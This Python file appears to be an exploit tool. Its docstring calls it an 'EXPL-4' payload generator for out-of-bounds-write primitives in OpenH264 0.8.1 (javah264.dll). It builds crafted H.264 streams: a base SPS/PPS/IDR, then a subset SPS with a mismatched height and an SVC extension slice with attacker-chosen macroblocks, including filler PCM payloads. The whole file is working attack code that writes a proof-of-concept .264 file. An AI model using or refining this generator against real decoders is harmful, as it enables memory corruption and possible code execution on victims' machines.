"""EXPL-4 Band B payload generator (OpenH264 0.8.1 / javah264.dll OOB-write primitives).

Stream layout (no SEI, no AUD):
  SPS 256x64 (profile 66, 16x4 MB)  +  PPS 0  +  Subset SPS 0 (profile 83, 16xH MB)
  + IDR (base 64-MB picture, unchanged from live payload base)
  + [optional] NAL type 20 (SVC ext, dep 0, quality 0, idrFlag 1, no_inter_layer_pred 1)
    with first_mb = k and a sequence of coded MBs (mode-dependent).
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import bits
import cavlc_tables as T


def _next_sc(b, i):
    r4 = b.find(b'\x00\x00\x00\x01', i); r3 = b.find(b'\x00\x00\x01', i)
    if r4 < 0 and r3 < 0: return -1, 0
    if r4 >= 0 and (r3 < 0 or r4 <= r3):
        return r4, 4
    return r3, 3


def split_nals(b):
    """Split like mkpoc_live.py: boundaries at the 3-byte 00 00 01 pattern (a 4-byte
    start code therefore leaves its leading zero as a trailing zero of the prior NAL,
    which the decoder strips in ParseNalHeader)."""
    i = 0; out = []
    while i < len(b):
        j = b.find(b'\x00\x00\x01', i)
        if j < 0: break
        st = j + 3
        k = b.find(b'\x00\x00\x01', st)
        if k < 0: k = len(b)
        out.append((b[st] & 0x1f, b[st], b[st+1:k]))
        i = k
    return out


def read_sps_basic(d):
    r = bits.R(bits.unesc(d))
    prof = r.u(8); r.u(8); r.u(8); r.ue()
    if prof in (100,110,122,244,44,83,86,118,128,138,139,134,135):
        ch = r.ue()
        if ch == 3: r.u(1)
        r.ue(); r.ue(); r.u(1); r.u(1)
    l2fnm4 = r.ue(); poct = r.ue()
    poclsb = r.ue() if poct == 0 else None
    mr = r.ue(); gaps = r.u(1); w = r.ue(); h = r.ue(); fmo = r.u(1)
    mbaff = r.u(1) if not fmo else 0
    d8 = r.u(1); crop = r.u(1)
    if crop: [r.ue() for _ in range(4)]
    vui = r.u(1)
    return dict(prof=prof, l2fnm4=l2fnm4, poct=poct, poclsb=poclsb, mr=mr, gaps=gaps,
                w=w, h=h, fmo=fmo, mbaff=mbaff, d8=d8, crop=crop, vui=vui)


def read_idr_hdr(d, l2fnm4, poct, poclsb):
    rr = bits.R(bits.unesc(d))
    rr.ue(); rr.ue(); rr.ue()
    fn = rr.u(l2fnm4 + 4); idrp = rr.ue()
    if poct == 0: rr.u(poclsb + 4)
    return fn, idrp


DISABLE_DEBLOCK = 0

def build_stream(src, H, first_mb, mbs, outpath, src_sps_override=None, src_idr_override=None, disable_deblock=None):
    global DISABLE_DEBLOCK
    if disable_deblock is not None: DISABLE_DEBLOCK = disable_deblock
    """src: source file with base SPS/PPS/IDR.  H: subset SPS height in MB (16xH).
       first_mb: ext slice first_mb (None -> no ext slice).  mbs: list of (kind, kwargs)."""
    b = open(src, 'rb').read()
    ns = split_nals(b)
    sps = src_sps_override or [d for t,h,d in ns if t == 7][0]
    pps = [d for t,h,d in ns if t == 8][0]
    idr = src_idr_override or [d for t,h,d in ns if t == 5][0]
    sp = read_sps_basic(sps)
    fn, idrp = read_idr_hdr(idr, sp['l2fnm4'], sp['poct'], sp['poclsb'])
    out = bytearray()
    out += b'\x00\x00\x00\x01' + bytes([0x67]) + sps
    out += b'\x00\x00\x00\x01' + bytes([0x68]) + pps
    w2 = bits.W(); w2.u(83, 8); w2.u(0xC0, 8); w2.u(10, 8)
    w2.ue(0); w2.ue(1); w2.ue(0); w2.ue(0); w2.u(0,1); w2.u(0,1)
    w2.ue(sp['l2fnm4']); w2.ue(sp['poct'])
    if sp['poct'] == 0: w2.ue(sp['poclsb'])
    w2.ue(sp['mr']); w2.u(1,1); w2.ue(sp['w']); w2.ue(H - 1)
    w2.u(1,1); w2.u(sp['d8'],1); w2.u(0,1); w2.u(0,1)
    w2.u(0,1); w2.u(0,2); w2.u(0,1); w2.u(1,2); w2.u(0,1); w2.u(1,1)
    w2.u(0,1)
    rbsp = w2.bytes() + b'\x80'
    out += b'\x00\x00\x00\x01' + bytes([0x6F]) + bits.esc(rbsp)
    out += b'\x00\x00\x00\x01' + bytes([0x65]) + idr
    if first_mb is not None:
        w = bits.W()
        w.ue(first_mb); w.ue(2); w.ue(0)
        w.u(fn, sp['l2fnm4'] + 4); w.ue(idrp)
        w.u(0,1); w.u(0,1)
        w.se(-4); w.ue(DISABLE_DEBLOCK)
        if DISABLE_DEBLOCK != 1:
            w.se(0); w.se(0)
        for kind, kw in mbs:
            write_mb(w, kind, kw)
        w.bits.append(1)
        while len(w.bits) % 8: w.bits.append(0)
        hb = bytes(int(''.join(map(str, w.bits[i:i+8])), 2) for i in range(0, len(w.bits), 8))
        out += b'\x00\x00\x00\x01' + bytes([0x74]) + bytes([0x40, 0x80, 0x04]) + bits.esc(hb)
    open(outpath, 'wb').write(bytes(out))
    return len(out)


# ---------------- CAVLC encoding helpers ----------------
def _decode_coeff_token(bs, nC, chroma_dc=False):
    if chroma_dc:
        x = int(''.join(map(str, bs[:8])).ljust(8, '0'), 2)
        idx, cnt = T.g_kuiVlcChromaTable[x]
        return (T.g_kuiVlcTrailingOneTotalCoeffTable[idx][0],
                T.g_kuiVlcTrailingOneTotalCoeffTable[idx][1], cnt)
    nc_map = T.g_kuiNcMapTable[min(nC, 16)]
    x = int(''.join(map(str, bs[:8])).ljust(8, '0'), 2)
    if nc_map <= 2:
        if x < T.g_kuiVlcTableNeedMoreBitsThread[nc_map]:
            mbc = [T.g_kuiVlcTableMoreBitsCount0, T.g_kuiVlcTableMoreBitsCount1,
                   T.g_kuiVlcTableMoreBitsCount2][nc_map][x]
            y = int(''.join(map(str, bs[8:8+mbc])).ljust(mbc, '0'), 2)
            tab = ([T.g_kuiVlcTable_0_0, T.g_kuiVlcTable_0_1, T.g_kuiVlcTable_0_2, T.g_kuiVlcTable_0_3],
                   [T.g_kuiVlcTable_1_0, T.g_kuiVlcTable_1_1, T.g_kuiVlcTable_1_2, T.g_kuiVlcTable_1_3],
                   [T.g_kuiVlcTable_2_0, T.g_kuiVlcTable_2_1, T.g_kuiVlcTable_2_2, T.g_kuiVlcTable_2_3])
            idx, cnt = tab[nc_map][x][y]
            return (T.g_kuiVlcTrailingOneTotalCoeffTable[idx][0],
                    T.g_kuiVlcTrailingOneTotalCoeffTable[idx][1], 8 + cnt)
        tab = [T.g_kuiVlcTable_0, T.g_kuiVlcTable_1, T.g_kuiVlcTable_2][nc_map]
        idx, cnt = tab[x]
        return (T.g_kuiVlcTrailingOneTotalCoeffTable[idx][0],
                T.g_kuiVlcTrailingOneTotalCoeffTable[idx][1], cnt)
    x = int(''.join(map(str, bs[:6])).ljust(6, '0'), 2)
    idx, cnt = T.g_kuiVlcTable_3[x]
    if 4 <= idx <= 7:
        z = bs[6]
        sub = [T.g_kuiVlcTable_2_4, T.g_kuiVlcTable_2_5, T.g_kuiVlcTable_2_6, T.g_kuiVlcTable_2_7][idx-4]
        idx2, cnt2 = sub[z]
        return (T.g_kuiVlcTrailingOneTotalCoeffTable[idx2][0],
                T.g_kuiVlcTrailingOneTotalCoeffTable[idx2][1], 6 + cnt2)
    return (T.g_kuiVlcTrailingOneTotalCoeffTable[idx][0],
            T.g_kuiVlcTrailingOneTotalCoeffTable[idx][1], cnt)


def coeff_token_bits(nC, total_coeff, trailing_ones, chroma_dc=False):
    for L in range(1, 17):
        for v in range(1 << L):
            bs = [(v >> (L-1-i)) & 1 for i in range(L)]
            to, tc, used = _decode_coeff_token(bs + [0]*24, nC, chroma_dc)
            if used == L and to == trailing_ones and tc == total_coeff:
                return bs
    raise ValueError('no coeff_token nC=%d tc=%d to=%d' % (nC, total_coeff, trailing_ones))


def _find_code(tab, maxbits, wanted_value):
    for L in range(1, maxbits + 1):
        for x in range(1 << L):
            bits = [(x >> (L-1-i)) & 1 for i in range(L)]
            v = int(''.join(map(str, bits)) + '0' * (maxbits - L), 2)
            if tab[v][0] == wanted_value and tab[v][1] == L:
                return bits
    return None


def total_zeros_bits(total_coeff, zeros_left, chroma_dc=False):
    bits_map = T.g_kuiTotalZerosBitNumChromaMap if chroma_dc else T.g_kuiTotalZerosBitNumMap
    cnt = bits_map[total_coeff - 1]
    if chroma_dc:
        tab = [T.g_kuiTotalZerosChromaTable0, T.g_kuiTotalZerosChromaTable1,
               T.g_kuiTotalZerosChromaTable2][total_coeff-1]
    else:
        tab = getattr(T, 'g_kuiTotalZerosTable%d' % (total_coeff-1))
    b = _find_code(tab, cnt, zeros_left)
    if b is None:
        raise ValueError('no total_zeros tc=%d z=%d' % (total_coeff, zeros_left))
    return b


def run_before_bits(zeros_left, run):
    cnt = T.g_kuiZeroLeftBitNumMap[zeros_left]
    if zeros_left < 7:
        tab = getattr(T, 'g_kuiZeroLeftTable%d' % (zeros_left - 1))
        b = _find_code(tab, cnt, run)
        if b is None: raise ValueError('run %d z %d' % (run, zeros_left))
        return b
    tab = T.g_kuiZeroLeftTable6
    if run <= 6:
        b = _find_code(tab, cnt, run)
        if b is not None: return b
    b = _find_code(tab, cnt, 7)
    if b is None: raise ValueError('run esc %d z %d' % (run, zeros_left))
    pre = run - 6
    return b + [0]*(pre-1) + [1]


def _enc_level_bits(code, suffix_len):
    """Encode raw CAVLC level code (before +adj) with given suffixLength; returns (bits, new_suffix)."""
    suffix = suffix_len
    if suffix == 0:
        if code < 14:
            pre, ssize, rest = code, 0, 0
        elif code < 14 + 16:
            pre, ssize, rest = 14, 4, code - 14
        else:
            pre, ssize, rest = 15, 12, code - 30
    else:
        lim = 14 << suffix
        if code < lim:
            pre = code >> suffix; ssize = suffix; rest = code & ((1 << suffix) - 1)
        else:
            pre, ssize, rest = 15, 12, code - (15 << suffix)
    b = [0]*pre + [1]
    if ssize:
        b += [(rest >> (ssize-1-i)) & 1 for i in range(ssize)]
    suffix += 1 if suffix == 0 else 0
    thr = 3 << (suffix - 1)
    # decoder updates suffix based on decoded level magnitude: |level| > thr
    # We pass level via closure-free param: caller recomputes; here derive |level| from code
    # decoded level: positive if code even: L=(code+2)>>1 ; negative if odd
    lvl = ((code + 2) >> 1) if (code & 1) == 0 else ((code + 2) >> 1)
    if (abs(lvl) > thr) and suffix < 6:
        suffix += 1
    return b, suffix


def cavlc_block(items, nC, chroma_dc=False, max_num_coeff=16, trailing=0):
    """items: list of (run_before, level) in DECODER'S iLevel/iRun index order:
       index 0 is the lowest scan position (written last by decoder loop i=tc-1..0);
       index tc-1 is the highest scan position. For index 0, run_before is its scan start."""
    tc = len(items)
    if tc == 0:
        return coeff_token_bits(nC, 0, 0, chroma_dc)
    to = trailing
    if to == 0 and all(abs(l) == 1 for r, l in items[:3]):
        to = min(tc, 3)
    total_zeros = sum(r for r, l in items)
    out = coeff_token_bits(nC, tc, to, chroma_dc)
    for i in range(to):
        out.append(0 if items[i][1] == 1 else 1)
    suffix = 1 if (tc > 10 and to < 3) else 0
    i = to
    while i < tc:
        l = items[i][1]
        adj = 2 if (i == to and to < 3) else 0
        target = (2*l - 2) if l > 0 else (2*(-l) - 1)
        code = target - adj
        if code < 0:
            raise ValueError('level 1 needs trailing one (tc=%d to=%d i=%d)' % (tc, to, i))
        b, suffix = _enc_level_bits(code, suffix)
        out += b
        i += 1
    if tc < max_num_coeff:
        out += total_zeros_bits(tc, total_zeros, chroma_dc)
    zl = total_zeros
    for i in range(0, tc - 1):
        run = items[i][0]
        if zl > 0:
            out += run_before_bits(zl, run)
            zl -= run
    return out


def write_mb(w, kind, kw):
    if kind == 'i16':
        w.ue(1 + kw.get('mode', 2) + 4 * kw.get('cbp_idx', 0))
        w.ue(kw.get('chroma', 0))
        w.se(kw.get('qp_delta', 0))
        # luma DC residual block (nC=0, table 0 total_coeff 0 -> '1')
        coeffs = kw.get('dc', None)  # list of (scan_pos, level)
        if not coeffs:
            w.u(1, 1)
        else:
            # single DC coefficient at scan position p (this is p in g_kuiLumaDcZigzagScan index)
            # scan positions: we place one coeff at index p (0..15) with run_before = p
            # decoder loops i=tc-1..0: iCoeffNum starts -1, += run[i]+1 -> for i=0 -> run0+1 = p+1 -> position p.
            items = [(coeffs[0][0], coeffs[0][1])]
            for b in cavlc_block(items, 0, chroma_dc=False, max_num_coeff=16):
                w.u(b, 1)
        ac = kw.get('ac')
        if ac is not None and [0,16,32,15,31,47][kw.get('cbp_idx', 0)] & 15:
            for blk in ac:
                for b in cavlc_block(blk, kw.get('nC', 0)):
                    w.u(b, 1)
        cbpv = [0,16,32,15,31,47][kw.get('cbp_idx', 0)] >> 4
        if cbpv in (1, 2):
            cdc = kw.get('chroma_dc')
            if cdc is None:
                raise ValueError('chroma cbp needs chroma_dc blocks')
            for blk in cdc:
                for b in cavlc_block(blk, 0, chroma_dc=True, max_num_coeff=4):
                    w.u(b, 1)
            if cbpv == 2:
                cac = kw.get('chroma_ac')
                if cac is None:
                    raise ValueError('chroma cbp 2 needs chroma_ac blocks')
                for blk in cac:
                    for b in cavlc_block(blk, kw.get('nC_chroma', 0)):
                        w.u(b, 1)
    elif kind == 'i4x4':
        w.ue(0)
        flags = kw.get('flags', [1]*16)
        rems = kw.get('rems')
        ri = 0
        for f in flags:
            w.u(f, 1)
            if f == 0:
                r = rems[ri] if rems is not None else kw.get('rem', 0)
                ri += 1
                w.u(r, 3)
        w.ue(kw.get('chroma', 0))
        cbp_idx = kw.get('cbp_idx', 3)
        w.ue(cbp_idx)
        if T.g_kuiIntra4x4CbpTable[cbp_idx] != 0:
            w.se(kw.get('qp_delta', 0))
            # residual blocks for each coded 4x4 luma block; caller may give list of blocks
            blocks = kw.get('blocks')
            if blocks is None:
                raise ValueError('i4x4 with cbp!=0 needs blocks')
            for blk in blocks:
                for b in cavlc_block(blk, kw.get('nC', 0)):
                    w.u(b, 1)
            # chroma DC/AC not supported in this helper unless blocks include them
    elif kind == 'pcm':
        w.ue(25)
        w.align()
        payload = kw['payload']
        assert len(payload) == 384
        for x in payload:
            for i in range(7, -1, -1): w.bits.append((x >> i) & 1)
    elif kind == 'raw':
        w.bits += kw['bits']
    else:
        raise ValueError(kind)


if __name__ == '__main__':
    kind = sys.argv[1] if len(sys.argv) > 1 else 'i16'
    H = int(sys.argv[2]) if len(sys.argv) > 2 else 17
    first = int(sys.argv[3]) if len(sys.argv) > 3 else 64
    n = int(sys.argv[4]) if len(sys.argv) > 4 else 1
    outp = sys.argv[5] if len(sys.argv) > 5 else 'out.264'
    src = sys.argv[6] if len(sys.argv) > 6 else r'[REDACTED_PATH]/b256x64_base.264'
    if kind == 'pcm':
        payload = bytes([0x41 + (i % 26) for i in range(384)])
        mbs = [('pcm', {'payload': payload}) for _ in range(n)]
    elif kind == 'i4x4':
        mbs = [('i4x4', {}) for _ in range(n)]
    elif kind == 'i16':
        mbs = [('i16', {}) for _ in range(n)]
    else:
        raise SystemExit('unknown kind')
    sz = build_stream(src, H, first, mbs, outp)
    print(outp, sz)
